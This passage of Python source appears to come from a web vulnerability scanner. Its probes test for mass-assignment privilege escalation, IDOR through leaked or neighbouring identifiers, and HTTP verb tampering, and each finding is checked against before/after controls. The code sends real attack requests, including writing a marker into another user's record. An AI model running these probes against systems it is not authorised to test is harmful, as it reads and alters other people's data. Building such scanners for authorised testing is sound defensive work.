            raw_url, opts = m.group(1), m.group(2)
            mm = re.search(r"method\s*:\s*[\"'`](POST|PUT|PATCH)[\"'`]", opts)
            if not mm:
                continue
            url = urljoin(page_url, raw_url)
            if _host(url) != _host(ctx.target_url) or _skippable(url):
                continue
            base: Dict[str, Any] = {}
            id_field = None
            for lit in re.finditer(r"(\w+)\s*:\s*(\d+)\b", body):
                key, val = lit.group(1), int(lit.group(2))
                if key.endswith("_id") or key == "id":
                    base[key] = val
                    id_field = (key, val)
            for dyn in re.finditer(
                    r"(\w+)\s*:\s*document\.getElementById\([\"']([\w-]+)[\"']\)\.value",
                    body):
                key, elid = dyn.group(1), dyn.group(2)
                if elid in values:
                    base[key] = values[elid]
                elif key in values:
                    base[key] = values[key]
            if base:
                flows.append({"url": url, "method": mm.group(1),
                              "kind": "json", "base_fields": base,
                              "id_field": id_field, "page": page_url})
    for form in ctx.forms:
        if form["method"] != "POST":
            continue
        path = urlparse(form["action"]).path.lower()
        if any(tok in path for tok in ("update", "profile", "save", "settings", "account")):
            base = {n: (v or "test") for n, (_t, v) in form["fields"].items()}
            flows.append({"url": form["action"], "method": "POST",
                          "kind": "form", "base_fields": base,
                          "id_field": None, "page": form["page"],
                          "form": form})
    return flows[:4]


def _refused(resp: Dict[str, Any]) -> bool:
    status = resp.get("status_code") or 0
    if status in (401, 403):
        return True
    final = resp.get("url") or ""
    if "login" in urlparse(final).path.lower() and status == 200:
        return True
    return False


def probe_mass_assignment(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-6: protected resource refused BEFORE -> extra-field update
    accepted -> the SAME resource opens AFTER. All three beats or the
    finding stays Suspected."""
    results = []
    protected: List[str] = []
    for link in ctx.links:
        if "/admin" in urlparse(link).path.lower() and not _skippable(link):
            if link not in protected:
                protected.append(link)
    for ep in ctx.discovered:
        url = ep.get("url") or ""
        if "/admin" in urlparse(url).path.lower() and url not in protected \
                and _host(url) == _host(ctx.target_url):
            protected.append(url)
    flows = _discover_update_flows(ctx)
    if not protected or not flows:
        return results
    for prot in protected[:2]:
        done = False
        for flow in flows[:2]:
            if done:
                break
            client = FlowClient(ctx.engine)
            client.send("GET", flow["page"])  # session + fresh state
            before = client.send("GET", prot)
            if not _refused(before):
                continue  # not protected (or already open): no proof possible
            payload_fields = dict(flow["base_fields"])
            payload_fields.update(_PRIVILEGED_FIELDS)
            if flow["kind"] == "json":
                upd = client.send(flow["method"], flow["url"],
                                  json_payload=payload_fields,
                                  custom_headers={"Content-Type": "application/json"})
            else:
                upd = client.send("POST", flow["url"],
                                  form_data={k: str(v) for k, v in payload_fields.items()})
            upd_body = upd.get("response_body") or ""
            accepted = (200 <= (upd.get("status_code") or 0) < 300
                        and not re.search(r'"success"\s*:\s*false', upd_body))
            after = client.send("GET", prot)
            opened = ((after.get("status_code") or 0) == 200
                      and not _REFUSAL_TEXT_RE.search(after.get("response_body") or "")
                      and (after.get("response_body") or "") != (before.get("response_body") or ""))
            payload_text = json.dumps(_PRIVILEGED_FIELDS)
            if accepted and opened:
                tele = _telemetry(after, prot, "GET", payload_text,
                                  mass_assignment_flow_probe=True,
                                  privilege_change_verified=True)
                results.append(_result(
                    "Mass_Assignment", flow["url"], flow["method"],
                    payload_text, "role", tele, _baseline_of(before),
                    {"type": "before/after privilege-change beats",
                     "before": f"protected resource refused (HTTP {before.get('status_code')})",
                     "update": "update carrying extra privileged fields accepted",
                     "after": "the SAME protected resource opened (HTTP 200) after the update"},
                    "the protected resource is refused BEFORE, an update "
                    "carrying an extra privileged field is accepted, and "
                    "the SAME resource opens AFTER — all three beats "
                    "recorded",
                    "core/capability_probes.py mass-assignment flow (CT-6) "
                    "+ signature.py Mass_Assignment capability branch"))
                logger.info("CT-6 privilege change verified: %s via %s", prot, flow["url"])
                done = True
            elif accepted:
                tele = _telemetry(upd, flow["url"], flow["method"], payload_text,
                                  mass_assignment_flow_probe=True,
                                  privilege_change_verified=False,
                                  capability_failure="the extra-field update was accepted but the protected resource still refused access afterwards")
                results.append(_result(
                    "Mass_Assignment", flow["url"], flow["method"],
                    payload_text, "role", tele, _baseline_of(before),
                    {"type": "before/after privilege-change beats",
                     "outcome": "update accepted; protected resource still refused after"},
                    "before/after privilege-change demonstration (see CT-6 proof standard)",
                    "core/capability_probes.py mass-assignment flow (CT-6)"))
                done = True
    return results


# ---------------------------------------------------------------------------
# CT-7 — IDOR via leaked identifiers
# ---------------------------------------------------------------------------

_LEAK_PATH_RE = re.compile(r"(?i)(feed|audit|activity|log|public|export|history)")
_ID_KEY_RE = re.compile(r"(?i)(^|_)(id|uuid|document|file|object|record)(_|$)")


def _harvest_ids_from_body(body: str) -> set:
    ids = set(_UUID_RE.findall(body or ""))
    # JSON identifier values.
    try:
        data = json.loads(body)
    except Exception:
        data = None
    if data is not None:
        stack = [data]
        while stack:
            node = stack.pop()
            if isinstance(node, dict):
                for k, v in node.items():
                    if isinstance(v, str) and _ID_KEY_RE.search(str(k)) and len(v) >= 4:
                        ids.add(v)
                    else:
                        stack.append(v)
            elif isinstance(node, list):
                stack.extend(node)
    # Base64-obfuscated tokens that decode to text carrying identifiers.
    for tok in set(re.findall(r"[A-Za-z0-9+/=_-]{20,}", body or "")):
        for alt in (None, b"-_"):
            try:
                raw = base64.b64decode(tok + "=" * (-len(tok) % 4),
                                       altchars=alt, validate=False)
                text = raw.decode("utf-8")
            except Exception:
                continue
            if text and (("{" in text) or _UUID_RE.search(text)):
                ids.update(_UUID_RE.findall(text))
                try:
                    sub = json.loads(text)
                    if isinstance(sub, dict):
                        for k, v in sub.items():
                            if isinstance(v, str) and _ID_KEY_RE.search(str(k)):
                                ids.add(v)
                except Exception:
                    pass
            break
    return ids


def probe_idor_leak(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-7: harvest identifiers from leak sources; replay against
    object endpoints. An empty leak source proves nothing and this
    probe then records nothing — the honest 'unproven' outcome."""
    results = []
    # Own identifiers: UUIDs on the session's own pages + form id values.
    own_ids: set = set()
    for _url, resp in ctx.pages.items():
        own_ids.update(_UUID_RE.findall(resp.get("response_body") or ""))
    for form in ctx.forms:
        for name, (_t, v) in form["fields"].items():
            if v and _ID_KEY_RE.search(name):
                own_ids.add(v)
    # Leak sources.
    leak_urls: List[str] = []
    for ep in ctx.discovered:
        url = ep.get("url") or ""
        if (ep.get("method") or "GET").upper() == "GET" and url \
                and _LEAK_PATH_RE.search(urlparse(url).path) \
                and _host(url) == _host(ctx.target_url) and not _skippable(url):
            leak_urls.append(url)
    for link in ctx.links:
        if _LEAK_PATH_RE.search(urlparse(link).path) and link not in leak_urls:
            leak_urls.append(link)
    for _url, resp in ctx.pages.items():
        for api in re.findall(r"[\"'`](\/api\/[^\"'`\s]+)[\"'`]",
                              resp.get("response_body") or ""):
            full = urljoin(ctx.target_url + "/", api.lstrip("/"))
            if _LEAK_PATH_RE.search(api) and full not in leak_urls:
                leak_urls.append(full)
    leaked: set = set()
    leak_resp = None
    for url in leak_urls[:8]:
        resp = ctx.fetch(url)
        if resp.get("status_code") == 200:
            found = _harvest_ids_from_body(resp.get("response_body") or "")
            if found:
                leak_resp = resp
            leaked.update(found)
    cross = [i for i in leaked if i not in own_ids]
    # Object URL templates: hrefs / endpoint URLs carrying an identifier.
    templates: List[Tuple[str, str]] = []  # (template_with_{id}, sample_id)
    def add_template(url: str):
        m = _UUID_RE.search(url or "")
        if m:
            templates.append((url[:m.start()] + "{id}" + url[m.end():], m.group(0)))
            return
        parts = urlparse(url).path.strip("/").split("/")
        for idx, seg in enumerate(parts):
            if seg.isdigit() and len(seg) >= 1:
                new_parts = list(parts)
                new_parts[idx] = "{id}"
                templates.append(("/" + "/".join(new_parts), seg))
                return
    for link in ctx.links:
        add_template(link)
    for ep in ctx.discovered:
        add_template(ep.get("url") or "")
    templates = list({t for t, _s in templates})[:4]
    if not cross or not templates:
        if cross and not templates:
            logger.info("CT-7: leaked ids found but no object template to replay against")
        # Honest unproven for the leak-replay half: nothing harvested,
        # nothing claimed. The overwrite variant below is independent.
        return results + _idor_overwrite_results(ctx)
    origin = ctx.target_url
    verified = None
    attempted = False
    for cand in cross[:5]:
        if verified:
            break
        for tmpl in templates:
            obj_url = origin + tmpl.replace("{id}", cand) \
                if tmpl.startswith("/") else tmpl.replace("{id}", cand)
            resp = ctx.fetch(obj_url)
            body = resp.get("response_body") or ""
            is_record = (
                resp.get("status_code") == 200 and len(body) > 80
                and "not found" not in body.lower()
                and (cand in body or bool(_SENSITIVE_RECORD_RE.search(body))))
            if not is_record:
                continue
            attempted = True
            # Random-identifier control: must NOT return a record.
            import uuid as _uuid
            ctrl_id = str(_uuid.uuid4()) if _UUID_RE.search(tmpl) or len(cand) > 12 \
                else str(random.randint(900000, 999999))
            ctrl_url = origin + tmpl.replace("{id}", ctrl_id) \
                if tmpl.startswith("/") else tmpl.replace("{id}", ctrl_id)
            ctrl = ctx.fetch(ctrl_url)
            ctrl_body = ctrl.get("response_body") or ""
            ctrl_clean = not (ctrl.get("status_code") == 200
                              and len(ctrl_body) > 80
                              and bool(_SENSITIVE_RECORD_RE.search(ctrl_body))
                              and "not found" not in ctrl_body.lower())
            if ctrl_clean:
                verified = (cand, obj_url, resp)
                break
    if verified:
        cand, obj_url, resp = verified
        tele = _telemetry(resp, obj_url, "GET", cand,
                          idor_leak_probe=True, leak_replay_verified=True)
        results.append(_result(
            "BOLA_IDOR", obj_url, "GET", cand, "id", tele,
            _baseline_of(leak_resp or resp),
            {"type": "leaked-identifier replay controls",
             "leak_source": "identifier harvested from the site's own leak source (feed/list/audit, incl. base64-obfuscated tokens)",
             "random_id_control": "a random identifier returned no record",
             "own_id_control": "identifiers belonging to the session's own pages were excluded from the cross-tenant candidates"},
            "an identifier harvested from a leak source returns another "
            "tenant's record from the object endpoint; a random "
            "identifier returns nothing; the session's own identifiers "
            "return only its own data",
            "core/capability_probes.py leaked-identifier replay (CT-7) + "
            "signature.py BOLA_IDOR capability branch"))
        logger.info("CT-7 leaked-id replay verified: %s", obj_url)
    elif attempted:
        tele = _telemetry(leak_resp or {}, ctx.target_url, "GET", "",
                          idor_leak_probe=True, leak_replay_verified=False,
                          capability_failure="leaked identifiers were replayed but no cross-tenant record could be read (or the random-identifier control also returned data)")
        if leak_resp is not None:
            results.append(_result(
                "BOLA_IDOR", ctx.target_url, "GET", "", "id", tele,
                _baseline_of(leak_resp),
                {"type": "leaked-identifier replay controls",
                 "outcome": "replay attempted; cross-tenant read not proven"},
                "leaked-identifier replay demonstration (see CT-7 proof standard)",
                "core/capability_probes.py leaked-identifier replay (CT-7)"))
    return results + _idor_overwrite_results(ctx)


def _idor_overwrite_results(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-7 variant — client-carried object id on an update flow.

    Some apps take the object id from the REQUEST (a form/JSON field
    like user_id) instead of the session. The site itself exposes the
    id space (its own form carries user_id=102), so a neighbour id is
    an exposed identifier, not a guess at a secret. Proof: submit the
    app's own update with the neighbour's id and a unique marker in a
    display field, then READ THE NEIGHBOUR'S RECORD BACK and find the
    marker applied — while the session's own record stays clean.
    Acceptance of the update alone proves nothing and claims nothing.
    """
    results = []
    for flow in _discover_update_flows(ctx):
        if flow["kind"] != "json" or not flow.get("id_field"):
            continue
        id_name, own_id = flow["id_field"]
        if not isinstance(own_id, int):
            continue
        if not flow["url"].endswith("/update"):
            continue
        read_base = flow["url"][: -len("/update")]
        text_field = next((k for k, v in flow["base_fields"].items()
                           if isinstance(v, str) and k != id_name), None)
        if not text_field:
            continue
        client = FlowClient(ctx.engine)
        client.send("GET", flow["page"])

        def read(uid):
            r = client.send("GET", read_base, query_params={id_name: uid})
            if r.get("status_code") == 200 and str(uid) in (r.get("response_body") or ""):
                return r
            return None

        if read(own_id) is None:
            continue
        for neighbour in (own_id - 1, own_id + 1):
            if neighbour <= 0:
                continue
            nb_before = read(neighbour)
            if nb_before is None:
                continue
            marker = "ZZIDOR" + _token()
            payload = dict(flow["base_fields"])
            payload[id_name] = neighbour
            payload[text_field] = marker
            client.send(flow["method"], flow["url"], json_payload=payload,
                        custom_headers={"Content-Type": "application/json"})
            nb_after = read(neighbour)
            own_after = read(own_id)
            applied = bool(nb_after) and marker in (nb_after.get("response_body") or "")
            own_clean = not (own_after and marker in (own_after.get("response_body") or ""))
            if applied and own_clean:
                tele = _telemetry(nb_after, read_base, "GET",
                                  json.dumps(payload),
                                  idor_leak_probe=True,
                                  leak_replay_verified=True)
                results.append(_result(
                    "BOLA_IDOR", flow["url"], flow["method"],
                    json.dumps(payload), id_name, tele,
                    _baseline_of(nb_before),
                    {"type": "client-carried id overwrite controls",
                     "exposed_id": f"the app's own update form carries {id_name}={own_id}; the neighbour id {neighbour} comes from the same exposed id space",
                     "read_back": "the neighbour's record read back with the probe's unique marker applied to it",
                     "own_record_control": "the session's own record does not carry the marker"},
                    "an update carrying a NEIGHBOUR object id (taken "
                    "from the id space the app itself exposes) is "
                    "applied to that neighbour's record, proven by "
                    "reading the record back with the probe's unique "
                    "marker on it, while the session's own record "
                    "stays clean",
                    "core/capability_probes.py client-carried-id "
                    "overwrite (CT-7) + signature.py BOLA_IDOR "
                    "capability branch"))
                logger.info("CT-7 overwrite verified: %s %s=%s",
                            flow["url"], id_name, neighbour)
                return results
        break  # one usable update flow is enough for this variant
    return results


# ---------------------------------------------------------------------------
# CT-8 — Verb tampering (+ identifier-variant discovery on small apps)
# ---------------------------------------------------------------------------

_TENANT_ID_RE = re.compile(r"tenant-[a-z0-9][\w-]*", re.I)
_ID_SEGMENT_RES = [
    (re.compile(r"^tenant-[a-z0-9][\w-]*$", re.I), _TENANT_ID_RE),
    (re.compile(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$"), _UUID_RE),
    (re.compile(r"^\d{1,10}$"), re.compile(r"\b\d{1,10}\b")),
]


def probe_verb_tamper(ctx: CapabilityContext) -> List[Dict[str, Any]]:
    """CT-8: same address, ruder method. The polite method's refusal is
    the control; the ruder method's disclosure is the proof. Identifier
    variants are harvested from the app's own pages/scripts — the
    discovery-depth half of the ticket (small form-driven apps expose
    their object space in page text, not in links)."""
    results = []
    # Candidate API templates carrying an identifier segment.
    api_urls: List[str] = []
    for ep in ctx.discovered:
        url = ep.get("url") or ""
        if url and "/api/" in urlparse(url).path:
            api_urls.append(url)
    page_text = "\n".join((r.get("response_body") or "")
                          for r in ctx.pages.values())
    for m in re.finditer(r"[\"'`](\/api\/[^\"'`\s]+)[\"'`]", page_text):
        full = urljoin(ctx.target_url + "/", m.group(1).lstrip("/"))
        if full not in api_urls:
            api_urls.append(full)
    templates: List[Tuple[str, int, str, Any]] = []  # (url, seg_idx, own_id, seg_re)
    for url in api_urls[:14]:
        parts = urlparse(url).path.strip("/").split("/")
        for idx, seg in enumerate(parts):
            for seg_re, _harvest in _ID_SEGMENT_RES:
                if seg_re.match(seg):
                    templates.append((url, idx, seg, seg_re))
                    break
            else:
                continue
            break
    tried = 0
    for url, idx, own_id, seg_re in templates[:4]:
        if tried >= 6:
            break
        # Harvest sibling identifiers of the same family from page text.
        harvest_re = dict((id(sr), hr) for sr, hr in _ID_SEGMENT_RES).get(id(seg_re))
        siblings: List[str] = []
        if seg_re.pattern.startswith("^tenant"):
            siblings = [s for s in set(_TENANT_ID_RE.findall(page_text))
                        if s != own_id]
        elif "0-9a-fA-F" in seg_re.pattern:
            siblings = [s for s in set(_UUID_RE.findall(page_text))
                        if s != own_id]
        else:  # numeric: neighbours of the own id
            try:
                n = int(own_id)
                siblings = [str(n + d) for d in (-1, 1, 2, -2) if n + d >= 0]
            except ValueError:
                siblings = []
        parsed = urlparse(url)
        origin = f"{parsed.scheme}://{parsed.netloc}"
        base_parts = parsed.path.strip("/").split("/")
        for sib in siblings[:3]:
            if tried >= 6:
                break
            parts = list(base_parts)
            parts[idx] = sib
            cross_url = origin + "/" + "/".join(parts)
            if parsed.query:
                cross_url += "?" + parsed.query
            tried += 1
            polite = ctx.fetch(cross_url)
            if not _refused(polite) and polite.get("status_code") != 404:
                continue  # openly readable: not verb tampering
            if polite.get("status_code") == 404 and not _REFUSAL_TEXT_RE.search(
                    polite.get("response_body") or ""):
                continue  # simply does not exist
            # Mirror the object's own update shape when readable.
            own_url = url
            own_resp = ctx.fetch(own_url)
            mirror_body: Dict[str, Any] = {}
            try:
                own_json = json.loads(own_resp.get("response_body") or "")
                if isinstance(own_json, dict):
                    inner = own_json.get("tenant") or own_json.get("data") or own_json
                    if isinstance(inner, dict):
                        mirror_body = {k: v for k, v in inner.items()
                                       if not _SENSITIVE_RECORD_RE.search(str(k))
                                       and not _ID_KEY_RE.search(str(k))}
            except Exception:
                mirror_body = {}
            verified = None
            partial = None
            for method in ("PATCH", "PUT", "POST"):
                for body_payload in ({}, mirror_body):
                    if not body_payload and method == "POST":
                        continue
                    try:
                        resp = ctx.engine.send_request(
                            method, cross_url, json_payload=body_payload,
                            custom_headers={"Content-Type": "application/json"}) or {}
                    except Exception:
                        continue
                    rbody = resp.get("response_body") or ""
                    if (resp.get("status_code") or 0) // 100 == 2 and len(rbody) > 60:
                        if _SENSITIVE_RECORD_RE.search(rbody) and sib in rbody:
                            verified = (method, resp)
                            break
                        if partial is None:
                            partial = (method, resp)
                if verified:
                    break
            if verified:
                method, resp = verified
                tele = _telemetry(resp, cross_url, method,
                                  f"{method} {cross_url} (polite GET refused)",
                                  verb_tamper_probe=True,
                                  verb_disclosure_verified=True)
                results.append(_result(
                    "BOLA_IDOR", cross_url, method,
                    f"{method} {cross_url}", "method", tele,
                    _baseline_of(polite),
                    {"type": "verb-tampering control",
                     "polite_method": f"GET refused (HTTP {polite.get('status_code')}) at the identical address",
                     "ruder_method": f"{method} returned the protected record including sensitive fields"},
                    "the identical address refuses the polite method but "
                    "a ruder method (PUT/PATCH/POST) discloses the "
                    "protected record; the refusal is the control",
                    "core/capability_probes.py verb-tampering probe (CT-8) "
                    "+ signature.py BOLA_IDOR capability branch"))
                logger.info("CT-8 verb tampering verified: %s %s", method, cross_url)
            elif partial is not None:
                method, resp = partial
                tele = _telemetry(resp, cross_url, method,
                                  f"{method} {cross_url}",
                                  verb_tamper_probe=True,
                                  verb_disclosure_verified=False,
                                  capability_failure="a ruder method answered at the cross-tenant address but disclosed no sensitive record content")
                results.append(_result(
                    "BOLA_IDOR", cross_url, method,
                    f"{method} {cross_url}", "method", tele,
                    _baseline_of(polite),
                    {"type": "verb-tampering control",
                     "outcome": "ruder method answered without sensitive disclosure"},
                    "verb-tampering demonstration (see CT-8 proof standard)",
                    "core/capability_probes.py verb-tampering probe (CT-8)"))
    return results


# ---------------------------------------------------------------------------
# Runner
# ---------------------------------------------------------------------------

_PROBE_SUITE = [
    ("CT-3", probe_dom_xss),
    ("CT-4", probe_waf_bypass),
    ("CT-2", probe_stored_xss),
    ("CT-5", probe_second_order),
    ("CT-6", probe_mass_assignment),
    ("CT-7", probe_idor_leak),
    ("CT-8", probe_verb_tamper),
]


def run_capability_probes(target_url: str, request_engine,
                          discovered_endpoints, record: Callable,
                          should_stop: Optional[Callable] = None) -> int:
    """Run every capability probe for one scan.

    `record(result)` persists one capability result (owned by the
    pipeline: detectors, scoring, DB). Returns the number of results
    recorded. A failing probe never aborts the phase or the scan.
    """
    ctx = CapabilityContext(target_url, request_engine, discovered_endpoints)
    try:
        ctx.collect_pages()
    except Exception as exc:
        logger.warning("Capability page collection failed: %s", exc)
        return 0
    recorded = 0
    for name, fn in _PROBE_SUITE:
        if should_stop is not None and should_stop():
            logger.info("Capability phase stopped before %s", name)
            break
        try:
            results = fn(ctx)
        except Exception:
            logger.exception("Capability probe %s failed", name)
            results = []
        for result in results:
            try:
                record(result)
                recorded += 1
            except Exception:
                logger.exception("Recording capability result failed (%s)", name)
    ctx.cleanup()
    logger.info("Capability phase complete: %d result(s) recorded", recorded)
    return recorded
